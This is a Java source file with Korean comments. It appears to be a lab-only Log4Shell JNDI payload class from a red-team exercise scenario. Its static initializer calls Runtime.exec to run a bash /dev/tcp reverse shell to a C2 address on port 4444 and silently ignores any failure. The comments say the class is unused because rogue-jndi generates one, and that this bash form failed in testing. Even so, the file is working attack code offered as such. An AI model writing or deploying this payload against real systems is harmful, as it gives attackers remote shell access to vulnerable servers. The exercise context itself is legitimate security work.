/**
 * 하늘로지스 1단계 — Log4Shell JNDI 리버스셸 클래스 (랩 전용)
 *
 * [사용하지 않음] rogue-jndi가 --command 옵션으로 클래스를 자동 생성하므로
 * 이 파일을 직접 컴파일할 필요 없다.
 *
 * 참고: bash Runtime.exec()는 리다이렉션(>&, /dev/tcp) 처리 문제로
 * 리버스셸이 연결되지 않는다 (2026-12-08 실측).
 * 01-ssh-tunnel-and-servers.sh에서 python3 base64 페이로드를 사용한다.
 *
 * 안전: 셸 연결 외 동작(파일 삭제·추가 다운로드·스캔) 없음 (S-06).
 */
public class ReverseShell {
    static {
        try {
            // C2 EC2 사설 IP — VPC 로컬 경로 (SSH 리버스 터널 → Kali)
            String host = "10.30.10.20";
            int port = 4444;
            Runtime rt = Runtime.getRuntime();
            String[] cmd = {
                "/bin/bash", "-c",
                "bash -i >& /dev/tcp/" + host + "/" + port + " 0>&1"
            };
            rt.exec(cmd);
        } catch (Exception e) {
            // 무시 — 셸 연결 실패 시 조용히 종료
        }
    }
}
